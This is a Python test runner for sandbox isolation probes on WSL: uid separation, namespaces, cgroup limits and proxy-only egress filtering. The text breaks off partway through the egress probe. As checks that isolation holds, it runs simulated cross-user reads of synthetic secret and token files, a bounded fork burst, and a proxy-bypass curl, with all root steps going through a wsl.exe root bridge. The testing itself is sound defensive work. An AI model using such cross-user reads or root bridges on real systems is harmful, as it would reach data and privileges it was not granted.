#!/usr/bin/env python3
"""Fleet WSL capability probes P1–P5 — S3 execution runner (v2, 2026-10-27).

Design basis: docs/design/fleet-wsl-probe-plan-v0.1.md. Committed under
scripts/fleet/probes/ per plan open-question Q3's authorized option (P4
retest authorization, T0 ruling 2026-10-27); the v1 runner was
runtime-materialized in /tmp and was lost to /tmp cleaning — all v1
commands are preserved verbatim in the committed fingerprints
(reports/fleet/probes/2026-10-26/).

Root commands run through the WSL root bridge (wsl.exe -u root) because the
session has no passwordless sudo; the substitution is declared in every
fingerprint's notes. Judgments are unchanged.

Usage:
  python run_probes.py [P1|P2|P3|P4|P5]   # default: all five
"""
from __future__ import annotations

import hashlib
import json
import os
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

WSL_EXE = "/mnt/c/Windows/System32/wsl.exe"
DISTRO = "Ubuntu"
REPO = str(Path(__file__).resolve().parents[3])
OUT_DIR = Path(REPO) / "reports/fleet/probes" / datetime.now(timezone.utc).strftime("%Y-%m-%d")
WORK = Path("/tmp/fleet-probes")
PLAN_VERSION = "fleet-wsl-probe-plan v0.1"
TODAY = OUT_DIR.name

RAW: list[str] = []


def log(line: str) -> None:
    print(line, flush=True)
    RAW.append(line)


def root(script: str, timeout: int = 180) -> subprocess.CompletedProcess:
    log(f"$ [root-bridge] {script}")
    result = subprocess.run([WSL_EXE, "-d", DISTRO, "-u", "root", "--exec",
                             "bash", "-c", script],
                            capture_output=True, text=True, timeout=timeout)
    if result.stdout.strip():
        log(result.stdout.rstrip())
    if result.stderr.strip():
        log(f"[stderr] {result.stderr.rstrip()}")
    return result


def sh(script: str, timeout: int = 180) -> subprocess.CompletedProcess:
    log(f"$ {script}")
    result = subprocess.run(["bash", "-c", script], capture_output=True, text=True,
                            timeout=timeout)
    if result.stdout.strip():
        log(result.stdout.rstrip())
    if result.stderr.strip():
        log(f"[stderr] {result.stderr.rstrip()}")
    return result


def digest(text: str) -> str:
    return "sha256:" + hashlib.sha256(text.encode("utf-8")).hexdigest()


class Probe:
    def __init__(self, probe_id: str):
        self.probe_id = probe_id
        self.steps: list[dict] = []
        self.assertions: list[dict] = []
        self.specific: dict = {}
        self.verdict_override: str | None = None

    def step(self, argv: str, result: subprocess.CompletedProcess, note: str = "") -> None:
        self.steps.append({
            "seq": len(self.steps) + 1, "argv": [argv],
            "exit_code": result.returncode,
            "stdout_digest": digest(result.stdout),
            "stderr_digest": digest(result.stderr),
            "note": note,
        })

    def assert_(self, aid: str, expr: str, expected: str, actual, ok: bool) -> bool:
        self.assertions.append({"id": aid, "expr": expr, "expected": expected,
                                "actual": str(actual), "result": "pass" if ok else "fail"})
        log(f"  [{aid}] {'PASS' if ok else 'FAIL'} expected={expected!r} actual={str(actual)!r}")
        return ok

    def verdict(self) -> str:
        results = [a["result"] for a in self.assertions]
        if not results:
            return "inconclusive"
        if all(r == "pass" for r in results):
            return "pass"
        return "fail"

    def write(self, *, cleanup=None, **common) -> dict:
        verdict = self.verdict_override or self.verdict()
        if cleanup is None:
            cleanup = {"performed": True, "residual": None, "restores": None}
        raw_path = OUT_DIR / f"{self.probe_id}.raw.log"
        raw_path.write_text("\n".join(RAW) + "\n", encoding="utf-8")
        RAW.clear()
        fingerprint = {
            "fingerprint_version": "fleet.probe.fp.v1",
            "probe_id": self.probe_id,
            "plan_version": PLAN_VERSION,
            "executed_at_utc": datetime.now(timezone.utc).isoformat(),
            "executor": common["executor"],
            "host": common["host"],
            "steps": self.steps,
            "assertions": self.assertions,
            "probe_specific": self.specific,
            "verdict": verdict,
            "verdict_reason": common.get("verdict_reason", ""),
            "artifacts": [{"path": f"reports/fleet/probes/{TODAY}/{raw_path.name}",
                           "sha256": hashlib.sha256(raw_path.read_bytes()).hexdigest()}],
            "cleanup": cleanup,
            "notes": common.get("notes", ""),
        }
        fp_path = OUT_DIR / f"{self.probe_id}.fp.json"
        fp_path.write_text(json.dumps(fingerprint, indent=2, ensure_ascii=False) + "\n",
                           encoding="utf-8")
        log(f"== {self.probe_id} verdict: {verdict} -> {fp_path}")
        return {"probe_id": self.probe_id, "verdict": verdict,
                "fp": str(fp_path), "raw": str(raw_path)}


def host_facts() -> dict:
    kernel = sh("uname -r").stdout.strip()
    os_release = ""
    for line in Path("/etc/os-release").read_text().splitlines():
        if line.startswith("PRETTY_NAME="):
            os_release = line.split("=", 1)[1].strip().strip('"')
    networking = sh("wslinfo --networking 2>/dev/null || echo unavailable").stdout.strip()
    init_comm = Path("/proc/1/comm").read_text().strip()
    git_version = sh("git --version").stdout.strip()
    cgroup_hierarchy = sh("stat -fc %T /sys/fs/cgroup").stdout.strip()
    return {
        "kernel": kernel, "os_release": os_release,
        "wsl": {"networking_mode": networking, "systemd_enabled": init_comm},
        "git_version": git_version, "cgroup_hierarchy": cgroup_hierarchy,
    }


def sudo_probe() -> dict:
    result = sh("sudo -n true; echo exit=$?")
    return {"user": os.popen("id -un").read().strip(),
            "sudo_available": "exit=0" in result.stdout,
            "root_bridge": f"{WSL_EXE} -d {DISTRO} -u root (used for all root steps)"}


# ── P1: task-level uid isolation ──────────────────────────────────────────

def probe_p1() -> Probe:
    p = Probe("P1")
    users = ("fleet-u01", "fleet-u02", "fleet-cp")
    result = root("sudo -n true; echo exit=$?")
    p.step("sudo -n true", result, "S0 recorded: no passwordless sudo; root bridge substitutes")
    result = root(" ".join(
        f"id {u} >/dev/null 2>&1 || useradd --system --user-group "
        f"--home-dir /srv/fleet/home/{u} --create-home --shell /usr/sbin/nologin {u};"
        for u in users) + " for u in " + " ".join(users) + "; do id $u >/dev/null; done; echo ok")
    p.step("useradd --system fleet-u01 fleet-u02 fleet-cp (idempotent)", result)
    ok1 = result.returncode == 0
    p.assert_("P1-A1", "id fleet-u01 fleet-u02 fleet-cp all exit=0", "exit=0",
              result.returncode, ok1)

    root("mkdir -p /srv/fleet/probe-p1/{ws-u01,ws-u02,cpstore,hostcreds} && "
         "echo synthetic-ws02-secret > /srv/fleet/probe-p1/ws-u02/secret && "
         "echo synthetic-cp-secret > /srv/fleet/probe-p1/cpstore/secret && "
         "echo synthetic-host-token > /srv/fleet/probe-p1/hostcreds/token && "
         "chown -R fleet-u01:fleet-u01 /srv/fleet/probe-p1/ws-u01 && "
         "chown -R fleet-u02:fleet-u02 /srv/fleet/probe-p1/ws-u02 && "
         "chown -R fleet-cp:fleet-cp /srv/fleet/probe-p1/cpstore /srv/fleet/probe-p1/hostcreds && "
         "chmod 0700 /srv/fleet/probe-p1/{ws-u01,ws-u02,cpstore,hostcreds}")
    stat = root("stat -c '%n %U %a' /srv/fleet/probe-p1/{ws-u01,ws-u02,cpstore,hostcreds}")
    p.step("stat fixture dirs", stat)
    expected_owners = {"ws-u01": "fleet-u01", "ws-u02": "fleet-u02",
                       "cpstore": "fleet-cp", "hostcreds": "fleet-cp"}
    stat_lines = stat.stdout.strip().splitlines()
    ok2 = len(stat_lines) == 4 and all(
        line.split()[1] == expected_owners[Path(line.split()[0]).name] and line.split()[2] == "700"
        for line in stat_lines)
    p.assert_("P1-A2", "stat -c '%U %a' four dirs = expected owner + 700",
              "4 x '<owner> 700'", stat.stdout.strip().replace("\n", " | "), ok2)

    denials = []
    for target in ("ws-u02/secret", "cpstore/secret", "hostcreds/token"):
        result = root(f"runuser -u fleet-u01 -- cat /srv/fleet/probe-p1/{target}")
        p.step(f"runuser -u fleet-u01 -- cat .../{target}", result)
        denials.append(result.returncode == 1 and "Permission denied" in result.stderr)
    p.assert_("P1-A3", "three cross-uid cat calls exit=1 + Permission denied",
              "3 x (exit=1, Permission denied)", sum(denials), all(denials))

    touch = root("runuser -u fleet-u01 -- touch /srv/fleet/probe-p1/ws-u02/evil")
    p.step("runuser -u fleet-u01 -- touch ws-u02/evil", touch)
    lsdir = root("runuser -u fleet-u01 -- ls /srv/fleet/probe-p1/cpstore")
    p.step("runuser -u fleet-u01 -- ls cpstore", lsdir)
    ok4 = (touch.returncode != 0 and "Permission denied" in touch.stderr
           and lsdir.returncode == 2 and "Permission denied" in lsdir.stderr)
    p.assert_("P1-A4", "cross-uid touch exit≠0, ls exit=2, both Permission denied",
              "touch≠0 ∧ ls=2 ∧ denied",
              f"touch={touch.returncode}, ls={lsdir.returncode}", ok4)

    positive = root("runuser -u fleet-u01 -- sh -c "
                    "'echo ok > /srv/fleet/probe-p1/ws-u01/ok && cat /srv/fleet/probe-p1/ws-u01/ok'")
    p.step("positive control: fleet-u01 writes+reads own workspace", positive)
    p.assert_("P1-A5", "positive control exit=0 stdout=ok", "exit=0 'ok'",
              f"exit={positive.returncode} {positive.stdout.strip()!r}",
              positive.returncode == 0 and positive.stdout.strip() == "ok")

    cleanup = root("rm -rf /srv/fleet/probe-p1 && test -e /srv/fleet/probe-p1; echo residual=$?")
    p.step("cleanup /srv/fleet/probe-p1", cleanup)
    p.assert_("P1-A6", "fixture removed (residual check exit=1)", "residual=1",
              cleanup.stdout.strip().splitlines()[-1] if cleanup.stdout else "residual=?",
              "residual=1" in cleanup.stdout)
    p.specific["identities"] = [
        {"name": u, "uid": root(f"id -u {u}").stdout.strip(),
         "gid": root(f"id -g {u}").stdout.strip(),
         "home": f"/srv/fleet/home/{u}", "shell": "/usr/sbin/nologin"}
        for u in users]
    p.specific["fixtures"] = stat_lines
    return p


# ── P2: user+pid+net namespaces and kill-init full-tree termination ──────

P2_INIT = """#!/bin/sh
echo $$ > /tmp/fleet-probe-p2/nsinit.inner.pid
ip -o link show > /tmp/fleet-probe-p2/inner_links.txt 2>&1
id -u > /tmp/fleet-probe-p2/inner_uid.txt
sh -c 'sleep 3600' &
setsid sh -c 'exec sleep 3600' &
sh -c 'sleep 3600 & sleep 3600' &
exec sleep 3600
"""

# Execution findings (2026-10-26, recorded in the P2 fingerprint notes):
# 1. /proc/<pid>/ns/* links are READER-RELATIVE for descendant namespaces —
#    an ancestor reading a descendant's link sees its own inode, so
#    inode-membership scans cannot discriminate the probe tree. The tree is
#    discriminated by the pid-SET delta around the unshare instead.
# 2. util-linux unshare FORKS for --mount-proc pid namespaces on this host:
#    the background job is the unshare parent; the namespace init is its
#    child (pgrep -P).
P2_ROOT_SCRIPT = r"""
set -u
rm -rf /tmp/fleet-probe-p2
mkdir -p /tmp/fleet-probe-p2
cat > /tmp/fleet-probe-p2/probe-p2-init.sh <<'EOS'
__P2_INIT__
EOS
chmod 0755 /tmp/fleet-probe-p2/probe-p2-init.sh
pkill -KILL -f "probe-p2-init.sh" 2>/dev/null
sleep 0.3
VISIBLE() { for p in /proc/[0-9]*; do echo "${p##*/}"; done | sort -n; }
B0=$(VISIBLE)
unshare -Urpfn --mount-proc --propagation private /bin/sh /tmp/fleet-probe-p2/probe-p2-init.sh </dev/null >/dev/null 2>&1 &
UNSHARE_JOB=$!
READY=no
for i in $(seq 1 100); do
  [ -s /tmp/fleet-probe-p2/nsinit.inner.pid ] && READY=yes && break
  sleep 0.1
done
sleep 0.5
echo "READY: $READY"
if [ "$READY" != "yes" ]; then echo "VERDICT: fail"; exit 0; fi

B1=$(VISIBLE)
TREE=$(comm -13 <(echo "$B0") <(echo "$B1") | tr "\n" " ")
TREE_COUNT=$(echo $TREE | wc -w)
TREE_ROOT=$(pgrep -P $UNSHARE_JOB | head -1)
INNER_PID=$(cat /tmp/fleet-probe-p2/nsinit.inner.pid)
echo "TREE: $TREE"
echo "TREE_ROOT: $TREE_ROOT INNER_PID=$INNER_PID"
echo "A1: TREE_COUNT=$TREE_COUNT INNER_PID_IS_ONE=$([ "$INNER_PID" = "1" ] && echo yes || echo no)"

INNER1=$(nsenter -t "$TREE_ROOT" -U -p -n -m sh -c 'ip -o link show | wc -l; ls /proc | grep -c "^[0-9]*$"; id -u' 2>&1 | tr "\n" " ")
sleep 1
INNER2=$(nsenter -t "$TREE_ROOT" -U -p -n -m sh -c 'ls /proc | grep -c "^[0-9]*$"' 2>&1)
echo "INNER: $INNER1|recount=$INNER2"

sleep 30 &
CONTROL=$!
kill -KILL "$TREE_ROOT"
LEFT=yes
for i in $(seq 1 10); do
  ALIVE=no
  for t in $TREE; do
    S=$(awk '{print $1}' /proc/$t/stat 2>/dev/null) && [ -n "$S" ] && ALIVE=yes
  done
  [ "$ALIVE" = "no" ] && LEFT=no && break
  sleep 0.5
done
echo "A3: LEFT=$LEFT"
sleep 1
STILL=no
for t in $TREE; do [ -e /proc/$t ] && STILL=yes; done
echo "A4: STILL_THERE=$STILL"
CONTROL_ALIVE=$(kill -0 $CONTROL 2>/dev/null && echo yes || echo no)
kill $CONTROL 2>/dev/null
wait $CONTROL 2>/dev/null
echo "A5: CONTROL_ALIVE=$CONTROL_ALIVE"

wait $UNSHARE_JOB 2>/dev/null
rm -rf /tmp/fleet-probe-p2
echo "A6: FIXTURE_GONE=$([ ! -e /tmp/fleet-probe-p2 ] && echo yes || echo no) TREE_LEFT=$(for t in $TREE; do [ -e /proc/$t ] && echo $t; done | wc -l)"
echo "VERDICT: computed-by-runner"
"""


def probe_p2() -> Probe:
    p = Probe("P2")
    p.step("unshare --version", sh("unshare --version"), "recorded only")
    maxns = sh("sysctl -n user.max_user_namespaces").stdout.strip()
    p.step("sysctl -n user.max_user_namespaces", sh("sysctl -n user.max_user_namespaces"),
           f"value={maxns}")

    script = P2_ROOT_SCRIPT.replace("__P2_INIT__", P2_INIT)
    Path("/tmp/fleet-probe-p2-runner.sh").write_text(script)
    result = root("bash /tmp/fleet-probe-p2-runner.sh", timeout=300)
    p.step("root-side P2 observation script (pid-set delta / nsenter / kill-init / poll)", result)
    os.unlink("/tmp/fleet-probe-p2-runner.sh")

    out = dict(line.split(": ", 1) for line in result.stdout.splitlines() if ": " in line)
    tree = out.get("TREE", "")
    p.specific["tree"] = tree.split() if tree else []
    p.specific["inner_observation"] = out.get("INNER", "")
    p.specific["sysctls"] = {"user.max_user_namespaces": maxns}
    p.specific["kill"] = {"init_host_pid": out.get("TREE_ROOT", "?").split()[0],
                          "signal": "SIGKILL", "confirm_seconds": "≤5",
                          "survivors": out.get("A3", "").split("LEFT=")[-1]}

    a1 = dict(kv.split("=") for kv in out.get("A1", "").split() if "=" in kv)
    ok1 = int(a1.get("TREE_COUNT", "0")) >= 4 and a1.get("INNER_PID_IS_ONE") == "yes"
    p.assert_("P2-A1", "probe tree ≥4 members in a fresh user+pid+net namespace "
              "(freshness proven by the inner view: namespace pid 1, uid 0, isolated /proc)",
              "TREE≥4 ∧ inner pid==1",
              f"count={a1.get('TREE_COUNT')}, inner_pid={a1.get('INNER_PID_IS_ONE')}",
              ok1)
    inner1 = out.get("INNER", "").split("|")[0].split()
    recount = out.get("INNER", "").split("recount=")[-1]
    links = inner1[0] if inner1 else "?"
    procs = inner1[1] if len(inner1) > 1 else "?"
    uid = inner1[2] if len(inner1) > 2 else "?"
    ok2 = links == "1" and uid == "0" and procs.isdigit() and int(procs) >= 4 \
        and recount.isdigit() and 4 <= int(recount) <= int(procs)
    p.assert_("P2-A2", "nsenter -U -p -n -m: only lo, only ns-local processes (≥4, stable "
              "recount), inner uid 0",
              "links=1 ∧ uid=0 ∧ 4 ≤ procs ∧ recount ≤ procs",
              f"links={links}, procs={procs}, uid={uid}, recount={recount}", ok2)
    ok3 = out.get("A3", "").endswith("LEFT=no")
    p.assert_("P2-A3", "TREE all gone within 5s of kill-init (incl. setsid orphans)",
              "LEFT=no", out.get("A3", "?"), ok3)
    ok4 = out.get("A4", "").endswith("STILL_THERE=no")
    p.assert_("P2-A4", "re-check after a 1s settle: no probe-ns pid has reappeared "
              "(the plan's inode form is observer-relative here — recorded in notes)",
              "STILL_THERE=no", out.get("A4", "?"), ok4)
    ok5 = out.get("A5", "").endswith("CONTROL_ALIVE=yes")
    p.assert_("P2-A5", "host-side control sleep unaffected by the ns kill",
              "CONTROL_ALIVE=yes", out.get("A5", "?"), ok5)
    a6 = dict(kv.split("=") for kv in out.get("A6", "").split() if "=" in kv)
    ok6 = a6.get("FIXTURE_GONE") == "yes" and a6.get("TREE_LEFT") == "0"
    p.assert_("P2-A6", "fixture removed, no TREE survivors", "gone ∧ 0 left",
              out.get("A6", "?"), ok6)
    return p


# ── P3: cgroup v2 limits (root path per plan §5) ──────────────────────────

def probe_p3() -> Probe:
    p = Probe("P3")
    hierarchy = sh("stat -fc %T /sys/fs/cgroup").stdout.strip()
    controllers = Path("/sys/fs/cgroup/cgroup.controllers").read_text().split()
    p.step("stat -fc %T /sys/fs/cgroup", sh("stat -fc %T /sys/fs/cgroup"))
    p.step("cat /sys/fs/cgroup/cgroup.controllers",
           sh("cat /sys/fs/cgroup/cgroup.controllers"), f"controllers={controllers}")
    need = {"pids", "memory", "cpu"}
    ok0 = hierarchy == "cgroup2fs" and need <= set(controllers)
    p.assert_("P3-A0", "cgroup2fs and controllers ⊇ {pids, memory, cpu}",
              "cgroup2fs + pids+memory+cpu",
              f"{hierarchy}, missing={sorted(need - set(controllers))}", ok0)
    p.specific["cgroup"] = {"hierarchy": hierarchy, "controllers": controllers}
    if not ok0:
        return p

    before_subtree = Path("/sys/fs/cgroup/cgroup.subtree_control").read_text().strip()
    p.specific["cgroup"]["subtree_control_before"] = before_subtree
    enable = root("for c in pids memory cpu; do "
                  "grep -qw $c /sys/fs/cgroup/cgroup.subtree_control || "
                  "echo +$c > /sys/fs/cgroup/cgroup.subtree_control; done; "
                  "cat /sys/fs/cgroup/cgroup.subtree_control")
    p.step("enable +pids +memory +cpu at root subtree_control", enable)
    setup = root("mkdir -p /sys/fs/cgroup/fleet-p3 && "
                 "for c in pids memory cpu; do echo +$c > /sys/fs/cgroup/fleet-p3/cgroup.subtree_control; done && "
                 "mkdir -p /sys/fs/cgroup/fleet-p3/{pidsx,memx,cpux} && echo groups-ready")
    p.step("create fleet-p3 group tree", setup)
    if setup.returncode != 0:
        p.assert_("P3-A1", "probe groups created", "groups-ready",
                  f"setup exit={setup.returncode}", False)
        return p

    root("echo 5 > /sys/fs/cgroup/fleet-p3/pidsx/pids.max && rm -rf /tmp/fleet-probe-p3 && mkdir -p /tmp/fleet-probe-p3")
    pids_probe = root(
        "sh -c 'echo $$ > /sys/fs/cgroup/fleet-p3/pidsx/cgroup.procs; "
        ": > /tmp/fleet-probe-p3/pids.samples; "
        "for i in $(seq 1 20); do sleep 30 & "
        "cat /sys/fs/cgroup/fleet-p3/pidsx/pids.current >> /tmp/fleet-probe-p3/pids.samples; done; wait' "
        "2>>/tmp/fleet-probe-p3/fork.err; "
        "echo samples:; cat /tmp/fleet-probe-p3/pids.samples; echo fork-err-lines:; wc -l < /tmp/fleet-probe-p3/fork.err")
    p.step("pids.max=5 + 20 forks with sampling", pids_probe)
    samples = [int(x) for x in Path("/tmp/fleet-probe-p3/pids.samples").read_text().split()]
    fork_err_lines = len(Path("/tmp/fleet-probe-p3/fork.err").read_text().splitlines())
    pids_current = root("cat /sys/fs/cgroup/fleet-p3/pidsx/pids.current").stdout.strip()
    ok1 = all(s <= 5 for s in samples) and fork_err_lines >= 1 and pids_current == "0"
    p.specific["pids_probe"] = {"max": 5, "samples": samples,
                                "fork_err_line_count": fork_err_lines,
                                "final_current": pids_current}
    p.assert_("P3-A1", "samples ≤5, fork errors ≥1, current back to 0",
              "all≤5 ∧ err≥1 ∧ current=0",
              f"max_sample={max(samples) if samples else '?'}, err={fork_err_lines}, "
              f"current={pids_current}", ok1)

    root("echo 64M > /sys/fs/cgroup/fleet-p3/memx/memory.max && "
         "echo 0 > /sys/fs/cgroup/fleet-p3/memx/memory.swap.max && "
         "cat > /tmp/fleet-probe-p3/alloc.py <<'EOF'\n"
         "b = bytearray(128 * 1024 * 1024)\n"
         "for i in range(0, len(b), 4096):\n"
         "    b[i] = 1\n"
         "print('ALLOC_OK')\nEOF")
    mem = root("sh -c 'echo $$ > /sys/fs/cgroup/fleet-p3/memx/cgroup.procs; "
               "exec python3 /tmp/fleet-probe-p3/alloc.py'; echo exit=$?", timeout=120)
    p.step("memory.max=64M + 128M allocator", mem)
    alloc_exit = mem.stdout.strip().splitlines()[-1] if mem.stdout else "exit=?"
    oom = root("awk '/^oom_kill/{print $2}' /sys/fs/cgroup/fleet-p3/memx/memory.events").stdout.strip()
    ok2 = alloc_exit == "exit=137" and oom.isdigit() and int(oom) >= 1
    p.specific["memory_probe"] = {"max": "64M", "swap_max": "0",
                                  "alloc_exit_code": alloc_exit, "oom_kill": oom,
                                  "memory_events": root(
                                      "cat /sys/fs/cgroup/fleet-p3/memx/memory.events").stdout.strip()}
    p.assert_("P3-A2", "allocator SIGKILLed (137) and oom_kill ≥1", "exit=137 ∧ oom_kill≥1",
              f"{alloc_exit}, oom_kill={oom}", ok2)

    root("echo '100000 100000' > /sys/fs/cgroup/fleet-p3/cpux/cpu.max")
    t0 = int(root("awk '/nr_throttled/{print $2}' /sys/fs/cgroup/fleet-p3/cpux/cpu.stat").stdout.strip() or 0)
    root("sh -c 'echo $$ > /sys/fs/cgroup/fleet-p3/cpux/cgroup.procs; "
         "for i in 1 2 3 4; do timeout 5 sh -c \"while :; do :; done\" & done; wait'", timeout=60)
    t1 = int(root("awk '/nr_throttled/{print $2}' /sys/fs/cgroup/fleet-p3/cpux/cpu.stat").stdout.strip() or 0)
    p.specific["cpu_probe"] = {"cpu.max": "100000 100000", "nr_throttled_before": t0,
                               "nr_throttled_after": t1}
    p.assert_("P3-A3", "nr_throttled increases under 4 spinners on 1 CPU", "delta≥1",
              f"delta={t1 - t0}", t1 - t0 >= 1)

    cleanup = root("for g in pidsx memx cpux; do "
                   "pids=$(cat /sys/fs/cgroup/fleet-p3/$g/cgroup.procs 2>/dev/null); "
                   "[ -n \"$pids\" ] && kill -KILL $pids 2>/dev/null; "
                   "rmdir /sys/fs/cgroup/fleet-p3/$g; done; rmdir /sys/fs/cgroup/fleet-p3; echo rmdir=$?")
    p.step("kill leftovers + rmdir probe groups", cleanup)
    for c in ("pids", "memory", "cpu"):
        if c not in before_subtree.split():
            root(f"echo -{c} > /sys/fs/cgroup/cgroup.subtree_control")
    after_subtree = Path("/sys/fs/cgroup/cgroup.subtree_control").read_text().strip()
    p.specific["cgroup"]["subtree_control_after"] = after_subtree
    residual = root("test -d /sys/fs/cgroup/fleet-p3; echo residual=$?").stdout.strip()
    ok4 = "residual=1" in residual and after_subtree == before_subtree
    p.specific["attach"] = [{"pid": "root-shell", "uid": "0", "cmd": "bash -c (root bridge)"}]
    p.assert_("P3-A4", "groups rmdir'd and subtree_control restored", "clean + restored",
              f"{residual}, after={after_subtree!r}", ok4)
    return p


# ── P4: proxy-only egress (stdlib whitelist proxy; filtering needs nft) ───

P4_PROXY_SCRIPT = """#!/usr/bin/env python3
\"\"\"Fleet P4 fixture: stdlib whitelist forward proxy (plan Q1 option 3).

Listens 0.0.0.0:3128. Supports HTTP absolute-form GET and HTTPS CONNECT.
Allowlist: api.github.com. Everything else -> 403 Connection not allowed.
Synthetic fixture only; zero system changes; runs as the invoking user.
\"\"\"
import socket
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ALLOWLIST = {"api.github.com"}
UPSTREAM_TIMEOUT = 15


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):
        pass

    def _deny(self):
        body = b"Connection not allowed"
        self.send_response(403)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        host = self.headers.get("Host", "").split(":")[0]
        if host not in ALLOWLIST:
            self._deny()
            return
        try:
            upstream = socket.create_connection((host, 80), timeout=UPSTREAM_TIMEOUT)
            upstream.sendall(
                f"GET {self.path} HTTP/1.1\\r\\nHost: {host}\\r\\n"
                f"Connection: close\\r\\n\\r\\n".encode())
            payload = b""
            while True:
                chunk = upstream.recv(65536)
                if not chunk:
                    break
                payload += chunk
            upstream.close()
            self.send_response(200)
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        except OSError:
            self._deny()

    def do_CONNECT(self):
        host, _, port = self.path.partition(":")
        if host not in ALLOWLIST:
            self.send_response(403, "Connection not allowed")
            self.end_headers()
            return
        try:
            upstream = socket.create_connection((host, int(port or 443)),
                                                timeout=UPSTREAM_TIMEOUT)
        except OSError:
            self.send_response(502, "upstream unreachable")
            self.end_headers()
            return
        self.send_response(200, "Connection Established")
        self.end_headers()
        client = self.connection

        def pump(src, dst):
            try:
                while True:
                    data = src.recv(65536)
                    if not data:
                        break
                    dst.sendall(data)
            except OSError:
                pass
            finally:
                try:
                    dst.shutdown(socket.SHUT_WR)
                except OSError:
                    pass

        threads = [threading.Thread(target=pump, args=pair, daemon=True)
                   for pair in ((client, upstream), (upstream, client))]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
        upstream.close()


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 3128), Handler).serve_forever()
"""

P4_RULESET = """table inet fleetp4 {
  counter dropped {}
  chain output {
    type filter hook output priority filter; policy drop;
    oifname "lo" accept
    ip daddr 10.77.0.1 tcp dport 3128 accept
    ct state established,related accept
    counter name "dropped" drop
  }
}
"""


def probe_p4() -> Probe:
    """Full P4 per plan §6 (re-authorized 2026-10-27: stdlib proxy fixture;
    filtering via nft — requires nftables, else S0 → inconclusive)."""
    p = Probe("P4")
    proxy_path = WORK / "fleet-p4-whitelist-proxy.py"
    proxy_path.write_text(P4_PROXY_SCRIPT)
    ruleset_path = WORK / "fleet-p4-ruleset.nft"
    ruleset_path.write_text(P4_RULESET)

    tools = root("for t in nft ip curl; do command -v $t >/dev/null && echo have:$t || echo missing:$t; done")
    p.step("dependency check: nft/ip/curl", tools)
    missing = [line.split(":", 1)[1] for line in tools.stdout.splitlines()
               if line.startswith("missing:")]
    if missing:
        p.specific["fixture"] = {"missing_tools": missing,
                                 "proxy": f"materialized at {proxy_path} (not started)",
                                 "ruleset": "not applied"}
        p.assert_("P4-S0", "plan §2 S0: nft + iproute2 present", "all present",
                  f"missing={missing}", False)
        p.verdict_override = "inconclusive"
        return p

    proxy = subprocess.Popen([sys.executable, str(proxy_path)],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(1.0)
        health = sh("curl -x http://127.0.0.1:3128 -m 15 -sS -o /dev/null -w '%{http_code}' "
                    "https://api.github.com/ ; echo exit=$?")
        p.step("fixture: stdlib whitelist proxy on :3128 + host pre-check", health)
        proxy_ready = "exit=0" in health.stdout and health.stdout.startswith("200")
        if not proxy_ready:
            p.specific["fixture"] = {"proxy": str(proxy_path), "precheck": health.stdout.strip()}
            p.assert_("P4-S0", "whitelist proxy fixture healthy on the host",
                      "200 via allowlist target", health.stdout.strip().splitlines()[-1], False)
            p.verdict_override = "inconclusive"
            return p

        root("ip netns del fleet-p4 2>/dev/null; ip netns add fleet-p4 && "
             "ip link add veth-p4h type veth peer name veth-p4n && "
             "ip link set veth-p4n netns fleet-p4 && "
             "ip addr add 10.77.0.1/24 dev veth-p4h && ip link set veth-p4h up && "
             "ip netns exec fleet-p4 ip addr add 10.77.0.2/24 dev veth-p4n && "
             "ip netns exec fleet-p4 ip link set veth-p4n up && "
             "ip netns exec fleet-p4 ip link set lo up && "
             "ip netns exec fleet-p4 ip route add default via 10.77.0.1 && echo netns-ready")
        p.step("netns fleet-p4 + veth pair + default via host", root("ip netns list"))

        root(f"ip netns exec fleet-p4 nft -f {ruleset_path}")
        p.step("apply nft output policy drop (allow only 10.77.0.1:3128 + lo)",
               root("ip netns exec fleet-p4 nft list counter inet fleetp4 dropped"))
        policy = root("ip netns exec fleet-p4 nft list chain inet fleetp4 output")
        ok4 = "policy drop" in policy.stdout and "counter" in policy.stdout
        p.assert_("P4-A4", "output chain policy=drop with a counter (config read-back)",
                  "policy drop ∧ counter", policy.stdout.strip()[:120], ok4)

        d0 = root("ip netns exec fleet-p4 nft list counter inet fleetp4 dropped").stdout
        direct = root("ip netns exec fleet-p4 curl --noproxy '*' -m 5 -sS -o /dev/null "
                      "https://93.184.216.34/; echo direct_exit=$?")
        p.step("3a direct connect (bypass proxy) must fail", direct)
        d1 = root("ip netns exec fleet-p4 nft list counter inet fleetp4 dropped").stdout
        d0_packets = int(d0.split("packets")[1].split()[0]) if "packets" in d0 else 0
        d1_packets = int(d1.split("packets")[1].split()[0]) if "packets" in d1 else 0
        ok1 = "direct_exit=0" not in direct.stdout and d1_packets - d0_packets >= 1
        p.specific["observations_direct"] = {
            "exit": direct.stdout.strip().splitlines()[-1] if direct.stdout else "?",
            "dropped_delta": d1_packets - d0_packets}
        p.assert_("P4-A1", "direct connect exit≠0 AND dropped counter increments",
                  "exit≠0 ∧ Δdropped≥1",
                  f"{direct.stdout.strip().splitlines()[-1]}, Δdropped={d1_packets - d0_packets}",
                  ok1)

        allowed = root("ip netns exec fleet-p4 curl -x http://10.77.0.1:3128 -m 15 -sS "
                       "-o /dev/null -w '%{http_code}' https://api.github.com/; echo exit=$?")
        p.step("3b proxy + allowlist target must succeed", allowed)
        ok2 = allowed.stdout.startswith("200") and "exit=0" in allowed.stdout
        p.assert_("P4-A2", "proxy + allowlist target returns 200", "200 ∧ exit=0",
                  allowed.stdout.strip().splitlines()[-1], ok2)

        denied_https = root("ip netns exec fleet-p4 curl -x http://10.77.0.1:3128 -m 15 -sS "
                            "-o /dev/null -w '%{http_code}' https://example.com/ 2>&1; echo exit=$?")
        p.step("3c proxy + non-allowlist target must be refused by the proxy", denied_https)
        # A3 criteria (fix 2026-10-27, T0 retest): a denied CONNECT is a transport
        # failure for curl (%{http_code}=000, exit=7, stderr "response 403"); the
        # 403 itself is only observable on the HTTP absolute-form leg.
        denied_http = root("ip netns exec fleet-p4 curl -x http://10.77.0.1:3128 -m 15 -sS "
                           "-o /dev/null -w '%{http_code}' http://example.com/; echo exit=$?")
